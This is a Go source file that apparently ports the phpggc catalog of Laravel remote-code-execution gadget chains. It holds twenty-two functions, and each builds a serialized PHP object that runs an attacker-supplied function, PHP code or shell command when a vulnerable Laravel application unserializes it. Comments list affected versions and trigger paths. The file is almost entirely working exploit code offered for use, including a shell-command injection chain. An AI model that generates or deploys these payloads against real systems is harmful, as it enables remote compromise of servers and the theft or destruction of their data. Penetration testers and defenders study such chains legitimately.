package php

// This file ports the gadget chains in phpggc/gadgetchains/Laravel/RCE.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. Affected version ranges and gadget
// vectors are documented per-chain; see README.md for the catalog.

// laravelPendingBroadcast wraps a gadget object as the $events property
// of Illuminate\Broadcasting\PendingBroadcast. Vector for most Laravel
// chains is the PendingBroadcast::__destruct -> dispatch flow.
// includeEventProp toggles the second $event property (some chains
// declare it, others rely on a single-property PendingBroadcast).
func laravelPendingBroadcast(events Node, event Node, includeEventProp bool) Node {
	if includeEventProp {
		return Object(
			"Illuminate\\Broadcasting\\PendingBroadcast",
			Prot("events", events),
			Prot("event", event),
		)
	}

	return Object(
		"Illuminate\\Broadcasting\\PendingBroadcast",
		Prot("events", events),
	)
}

// LaravelRCE1 builds the Laravel 5.4.27 chain by cfreal:
// PendingBroadcast -> Faker\Generator whose $formatters["dispatch"] is
// the function name. Vector: __destruct.
func LaravelRCE1(function, parameter string) []byte {
	events := Object(
		"Faker\\Generator",
		Prot("formatters", ArrayOf(Entry(Str("dispatch"), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE2 builds the Laravel 5.4.0-8.6.9+ chain by cfreal:
// PendingBroadcast -> Illuminate\Events\Dispatcher whose listeners[parameter]
// is [function]. Vector: __destruct.
func LaravelRCE2(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Events\\Dispatcher",
		Prot("listeners", ArrayOf(
			Entry(Str(parameter), ArrayOf(Entry(Int(0), Str(function)))),
		)),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE3 builds the Laravel 5.5.0-5.8.35 chain by cfreal:
// PendingBroadcast -> ChannelManager with customCreators[x] = function.
// Vector: __destruct.
func LaravelRCE3(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Notifications\\ChannelManager",
		Prot("app", Str(parameter)),
		Prot("defaultChannel", Str("x")),
		Prot("customCreators", ArrayOf(Entry(Str("x"), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE4 builds the Laravel 5.4.0-8.6.9+ chain by cfreal:
// PendingBroadcast -> Illuminate\Validation\Validator whose public
// $extensions[""] = function. Vector: __destruct.
func LaravelRCE4(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Validation\\Validator",
		Pub("extensions", ArrayOf(Entry(Str(""), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE5 builds the Laravel 5.8.30 PHPCode chain by cfreal:
// PendingBroadcast -> Bus\Dispatcher with Mockery EvalLoader as the
// queue resolver, evaluating the code from a MockDefinition. Vector:
// __destruct. code is raw PHP wrapped in <?php ... ?> by phpggc.
func LaravelRCE5(code string) []byte {
	wrapped := "<?php " + code + " exit; ?>"
	events := Object(
		"Illuminate\\Bus\\Dispatcher",
		Prot("queueResolver", ArrayOf(
			Entry(Int(0), Object("Mockery\\Loader\\EvalLoader")),
			Entry(Int(1), Str("load")),
		)),
	)
	event := Object(
		"Illuminate\\Broadcasting\\BroadcastEvent",
		Pub("connection", Object(
			"Mockery\\Generator\\MockDefinition",
			Prot("config", Object(
				"Mockery\\Generator\\MockConfiguration",
				Prot("name", Str("abcdefg")),
			)),
			Prot("code", Str(wrapped)),
		)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE6 builds the Laravel 5.5.*-5.8.35 PHPCode chain by ambionics:
// MessageBag::__toString -> sprintf -> PendingBroadcast (RCE/5 inner).
// Vector: __destruct via MessageBag $format. code is raw PHP.
func LaravelRCE6(code string) []byte {
	wrapped := "<?php " + code + " exit; ?>"
	inner := laravelPendingBroadcast(
		Object(
			"Illuminate\\Bus\\Dispatcher",
			Prot("queueResolver", ArrayOf(
				Entry(Int(0), Object("Mockery\\Loader\\EvalLoader")),
				Entry(Int(1), Str("load")),
			)),
		),
		Object(
			"Illuminate\\Broadcasting\\BroadcastEvent",
			Pub("connection", Object(
				"Mockery\\Generator\\MockDefinition",
				Prot("config", Object(
					"Mockery\\Generator\\MockConfiguration",
					Prot("name", Str("abcdefg")),
				)),
				Prot("code", Str(wrapped)),
			)),
		),
		true,
	)

	return Dump(Object(
		"Illuminate\\Support\\MessageBag",
		Prot("messages", ArrayOf()),
		Prot("format", inner),
	))
}

// LaravelRCE7 builds the Laravel <= 8.16.1 chain by ambionics:
// PendingBroadcast -> Bus\Dispatcher with queueResolver="system" and
// CallQueuedClosure carrying the parameter. Vector: __destruct.
func LaravelRCE7(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Bus\\Dispatcher",
		Prot("queueResolver", Str(function)),
	)
	event := Object(
		"Illuminate\\Queue\\CallQueuedClosure",
		Prot("connection", Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE8 builds the Laravel 7.0.0-8.6.9+ chain by ambionics:
// GuzzleHttp FileCookieJar -> RequiredIf -> PhpOption\LazyOption whose
// callback is function and arguments[0] is parameter. Vector: __destruct
// fires writeCookies which __toString's the filename.
func LaravelRCE8(function, parameter string) []byte {
	lazy := Object(
		"PhpOption\\LazyOption",
		Priv("PhpOption\\LazyOption", "callback", Str(function)),
		Priv("PhpOption\\LazyOption", "arguments", ArrayOf(Entry(Int(0), Str(parameter)))),
	)
	requiredIf := Object(
		"Illuminate\\Validation\\Rules\\RequiredIf",
		Pub("condition", ArrayOf(
			Entry(Int(0), lazy),
			Entry(Int(1), Str("get")),
		)),
	)

	return Dump(Object(
		"GuzzleHttp\\Cookie\\FileCookieJar",
		Priv("GuzzleHttp\\Cookie\\FileCookieJar", "filename", requiredIf),
	))
}

// LaravelRCE9 builds the Laravel 5.4.0-9.1.8+ chain by Bee13oy:
// PendingBroadcast -> Bus\Dispatcher with 5 properties (container,
// pipeline, pipes, handlers, queueResolver) and BroadcastEvent with
// public connection=parameter. Vector: __destruct.
func LaravelRCE9(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Bus\\Dispatcher",
		Prot("container", Null()),
		Prot("pipeline", Null()),
		Prot("pipes", ArrayOf()),
		Prot("handlers", ArrayOf()),
		Prot("queueResolver", Str(function)),
	)
	event := Object(
		"Illuminate\\Broadcasting\\BroadcastEvent",
		Pub("connection", Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE10 builds the Laravel 5.6.0-9.1.8+ chain by Bee13oy:
// RequiredIf -> Auth\RequestGuard with call_user_func('system', 'id').
// Vector: __toString (RequiredIf is castable to string at trigger).
func LaravelRCE10(function, parameter string) []byte {
	guard := Object(
		"Illuminate\\Auth\\RequestGuard",
		Pub("callback", Str("call_user_func")),
		Pub("request", Str(function)),
		Pub("provider", Str(parameter)),
	)

	return Dump(Object(
		"Illuminate\\Validation\\Rules\\RequiredIf",
		Pub("condition", ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str("user")),
		)),
	))
}

// LaravelRCE11 builds the Laravel 5.4.0-9.1.8+ chain by Bee13oy:
// Symfony Mime SMimePart with _headers["dispatch"]=function, inhann
// property carrying PendingBroadcast with public $event / $events (not
// the usual protected form, and reversed order) where the inner Faker
// Generator's $formatters is a binding-reference (R:2) back to the
// SMimePart's own $_headers. Vector: __destruct.
func LaravelRCE11(function, parameter string) []byte {
	inhann := Object(
		"Illuminate\\Broadcasting\\PendingBroadcast",
		Pub("event", Str(parameter)),
		Pub("events", Object(
			"Faker\\Generator",
			Prot("formatters", RefBinding(2)),
		)),
	)

	return Dump(Object(
		"Symfony\\Component\\Mime\\Part\\SMimePart",
		Priv("Symfony\\Component\\Mime\\Part\\AbstractPart", "headers", Null()),
		Prot("_headers", ArrayOf(Entry(Str("dispatch"), Str(function)))),
		Pub("inhann", inhann),
	))
}

// LaravelRCE12 builds the Laravel 5.8.35 / 7.0.0 / 9.3.10 chain by
// Bee13oy: Monolog RollbarHandler -> RouteServiceProvider -> View
// Factory -> Symfony Console Application whose commandLoader is a
// Cache Repository whose store is a PhpOption\LazyOption that fires
// function(parameter). Vector: __destruct.
func LaravelRCE12(function, parameter string) []byte {
	lazy := Object(
		"PhpOption\\LazyOption",
		Priv("PhpOption\\LazyOption", "option", Null()),
		Priv("PhpOption\\LazyOption", "callback", Str(function)),
		Priv("PhpOption\\LazyOption", "arguments", ArrayOf(Entry(Int(0), Str(parameter)))),
	)
	cacheRepo := Object(
		"Illuminate\\Cache\\Repository",
		Prot("store", lazy),
	)
	consoleApp := Object(
		"Symfony\\Component\\Console\\Application",
		Priv("Symfony\\Component\\Console\\Application", "initialized", Bool(true)),
		Priv("Symfony\\Component\\Console\\Application", "commands", ArrayOf(
			Entry(Int(0), Object(
				"Illuminate\\Foundation\\AliasLoader",
				Prot("aliases", ArrayOf(Entry(Int(0), Str("key")))),
			)),
		)),
		Priv("Symfony\\Component\\Console\\Application", "commandLoader", cacheRepo),
	)
	viewFactory := Object(
		"Illuminate\\View\\Factory",
		Prot("finder", consoleApp),
	)
	routeProvider := Object(
		"Illuminate\\Foundation\\Support\\Providers\\RouteServiceProvider",
		Prot("app", viewFactory),
	)

	return Dump(Object(
		"Monolog\\Handler\\RollbarHandler",
		Priv("Monolog\\Handler\\RollbarHandler", "hasRecords", Bool(true)),
		Prot("rollbarLogger", routeProvider),
	))
}

// LaravelRCE13 builds the Laravel 5.3.0-9.5.1+ chain by ambionics:
// PendingBroadcast -> DatabaseManager whose extensions[function]=
// "array_filter" and app[config][database.default]=function. Vector:
// __destruct.
func LaravelRCE13(function, parameter string) []byte {
	events := Object(
		"Illuminate\\Database\\DatabaseManager",
		Prot("app", ArrayOf(Entry(Str("config"), ArrayOf(
			Entry(Str("database.default"), Str(function)),
			Entry(Str("database.connections"), ArrayOf(
				Entry(Str(function), ArrayOf(Entry(Int(0), Str(parameter)))),
			)),
		)))),
		Prot("extensions", ArrayOf(Entry(Str(function), Str("array_filter")))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE14 builds the Laravel 5.3.0-9.5.1+ chain by ambionics:
// PendingBroadcast -> Faker\ValidGenerator with DefaultGenerator
// supplying parameter and validator=function. Vector: __destruct.
func LaravelRCE14(function, parameter string) []byte {
	events := Object(
		"Faker\\ValidGenerator",
		Prot("generator", Object(
			"Faker\\DefaultGenerator",
			Prot("default", Str(parameter)),
		)),
		Prot("maxRetries", Int(1)),
		Prot("validator", Str(function)),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE15 builds the Laravel 5.5.0-v9.5.1+ chain by ambionics:
// PendingBroadcast -> QueueManager with connectors[func] = [
// RequestGuard, "user"]. The RequestGuard fires call_user_func via its
// protected $callback / $request / $provider. Vector: __destruct.
func LaravelRCE15(function, parameter string) []byte {
	guard := Object(
		"Illuminate\\Auth\\RequestGuard",
		Prot("callback", Str("call_user_func")),
		Prot("request", Str(function)),
		Prot("provider", Str(parameter)),
	)
	events := Object(
		"Illuminate\\Queue\\QueueManager",
		Prot("app", ArrayOf(Entry(Str("config"), ArrayOf(
			Entry(Str("queue.default"), Str("key")),
			Entry(Str("queue.connections.key"), ArrayOf(
				Entry(Str("driver"), Str("func")),
			)),
		)))),
		Prot("connectors", ArrayOf(Entry(Str("func"), ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str("user")),
		)))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE16 builds the Laravel 5.6.0-v9.5.1+ chain by Bee13oy:
// Monolog\Handler\RotatingFileHandler -> RequiredIf -> RequestGuard.
// Vector: __destruct fires rotate() which __toString's the
// filenameFormat (RequiredIf) which fires the guard's callback.
func LaravelRCE16(function, parameter string) []byte {
	guard := Object(
		"Illuminate\\Auth\\RequestGuard",
		Prot("callback", Str("call_user_func")),
		Prot("request", Str(function)),
		Prot("provider", Str(parameter)),
	)
	requiredIf := Object(
		"Illuminate\\Validation\\Rules\\RequiredIf",
		Pub("condition", ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str("user")),
		)),
	)

	return Dump(Object(
		"Monolog\\Handler\\RotatingFileHandler",
		Prot("mustRotate", Bool(true)),
		Prot("filename", Str("anything")),
		Prot("filenameFormat", requiredIf),
		Prot("dateFormat", Str("l")),
	))
}

// LaravelRCE17 builds the Laravel 10.31.0 chain by Lukas Maibaum + ssst0n3:
// PendingSingletonResourceRegistration -> DatabaseManager. The registrar's
// __destruct fires registerSingleton -> app[config][database.default].
// Vector: __destruct.
func LaravelRCE17(function, parameter string) []byte {
	db := Object(
		"Illuminate\\Database\\DatabaseManager",
		Prot("app", ArrayOf(Entry(Str("config"), ArrayOf(
			Entry(Str("database.default"), Str(function)),
			Entry(Str("database.connections"), ArrayOf(
				Entry(Str(function), Str("a"+parameter)),
			)),
		)))),
		Prot("factory", Str("anything")),
		Prot("extensions", ArrayOf(Entry(Str(function), Str("array_filter")))),
	)

	return Dump(Object(
		"Illuminate\\Routing\\PendingSingletonResourceRegistration",
		Prot("registrar", db),
		Prot("name", Str("name")),
		Prot("controller", Str("controller")),
		Prot("options", ArrayOf()),
	))
}

// LaravelRCE18 builds the Laravel 10.31.0 PHPCode chain by ssst0n3:
// GuzzleHttp FileCookieJar -> RequiredIf -> PHPUnit MockTrait whose
// classCode is the raw PHP. Vector: __destruct.
func LaravelRCE18(code string) []byte {
	mock := Object(
		"PHPUnit\\Framework\\MockObject\\Generator\\MockTrait",
		Priv("PHPUnit\\Framework\\MockObject\\Generator\\MockTrait", "classCode", Str(code+"exit;")),
		Priv("PHPUnit\\Framework\\MockObject\\Generator\\MockTrait", "mockName", Str("asd")),
	)
	requiredIf := Object(
		"Illuminate\\Validation\\Rules\\RequiredIf",
		Pub("condition", ArrayOf(
			Entry(Int(0), mock),
			Entry(Int(1), Str("generate")),
		)),
	)

	return Dump(Object(
		"GuzzleHttp\\Cookie\\FileCookieJar",
		Priv("GuzzleHttp\\Cookie\\FileCookieJar", "filename", requiredIf),
	))
}

// LaravelRCE19 builds the Laravel 10.34 Command-injection chain by
// Synacktiv: Illuminate\Support\Sleep with duration ->
// InvokableComponentVariable whose callable is a Laravel\Prompts\Terminal
// whose initialTtyMode injects the command via shell metacharacters
// in stty. Vector: __destruct. command is raw shell, wrapped in `;<cmd>;#`.
func LaravelRCE19(command string) []byte {
	terminal := Object(
		"Laravel\\Prompts\\Terminal",
		Pub("initialTtyMode", Str(";"+command+";#")),
	)
	invokable := Object(
		"Illuminate\\View\\InvokableComponentVariable",
		Pub("callable", ArrayOf(
			Entry(Int(0), terminal),
			Entry(Int(1), Str("restoreTty")),
		)),
	)

	return Dump(Object(
		"Illuminate\\Support\\Sleep",
		Pub("shouldSleep", Bool(true)),
		Pub("duration", invokable),
	))
}

// LaravelRCE20 builds the Laravel 5.6-10.x chain by Synacktiv:
// PendingResourceRegistration -> ResourceRegistrar -> RequiredIf ->
// RequestGuard with parameter being 1 (integer for provider). Vector:
// __destruct fires __toString on $name which triggers RequiredIf.
func LaravelRCE20(function, parameter string) []byte {
	guard := Object(
		"Illuminate\\Auth\\RequestGuard",
		Prot("callback", Str(function)),
		Prot("request", Str(parameter)),
		Prot("provider", Int(1)),
	)
	requiredIf := Object(
		"Illuminate\\Validation\\Rules\\RequiredIf",
		Pub("condition", ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str("user")),
		)),
	)

	return Dump(Object(
		"Illuminate\\Routing\\PendingResourceRegistration",
		Prot("registrar", Object(
			"Illuminate\\Routing\\ResourceRegistrar",
			Prot("router", Null()),
		)),
		Prot("name", requiredIf),
		Prot("registered", Bool(false)),
	))
}

// LaravelRCE21 builds the Laravel 5.1.* chain by Bee13oy:
// Swift_KeyCache_DiskKeyCache -> Mockery\Generator\DefinedTargetClass
// -> Faker\ValidGenerator -> DefaultGenerator. Vector: __destruct via
// disk cache flush -> ReflectionClass on DefinedTargetClass.
func LaravelRCE21(function, parameter string) []byte {
	validator := Object(
		"Faker\\ValidGenerator",
		Prot("generator", Object(
			"Faker\\DefaultGenerator",
			Prot("default", Str(parameter)),
		)),
		Prot("validator", Str(function)),
		Prot("maxRetries", Int(9)),
	)
	target := Object(
		"Mockery\\Generator\\DefinedTargetClass",
		Priv("Mockery\\Generator\\DefinedTargetClass", "rfc", validator),
	)

	return Dump(Object(
		"Swift_KeyCache_DiskKeyCache",
		Priv("Swift_KeyCache_DiskKeyCache", "_keys", ArrayOf(
			Entry(Str("fallingskies"), ArrayOf(
				Entry(Str("fallingskies"), Str("fallingskies")),
			)),
		)),
		Priv("Swift_KeyCache_DiskKeyCache", "_path", target),
	))
}

// LaravelRCE22 builds the Laravel v10.0.0-v11.34.2+ chain by Synacktiv:
// PendingBroadcast -> CommonMark Environment with PrioritizedList of
// ListenerData whose listener is a ChainedBatchTruthTest with callback=
// function. Vector: __destruct fires dispatch -> league/event ->
// ChainedBatchTruthTest::__invoke -> call_user_func(callback, event).
func LaravelRCE22(function, parameter string) []byte {
	listener := Object(
		"Illuminate\\Support\\Testing\\Fakes\\ChainedBatchTruthTest",
		Prot("callback", Str(function)),
	)
	listenerData := Object(
		"League\\CommonMark\\Event\\ListenerData",
		Priv("League\\CommonMark\\Event\\ListenerData", "event", Str("\\Illuminate\\Broadcasting\\Channel")),
		Priv("League\\CommonMark\\Event\\ListenerData", "listener", listener),
	)
	prio := Object(
		"League\\CommonMark\\Util\\PrioritizedList",
		Priv("League\\CommonMark\\Util\\PrioritizedList", "list", ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), listenerData))),
		)),
	)
	env := Object(
		"League\\CommonMark\\Environment\\Environment",
		Priv("League\\CommonMark\\Environment\\Environment", "extensionsInitialized", Bool(true)),
		Priv("League\\CommonMark\\Environment\\Environment", "listenerData", prio),
	)
	event := Object(
		"Illuminate\\Broadcasting\\Channel",
		Pub("name", Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(env, event, true))
}
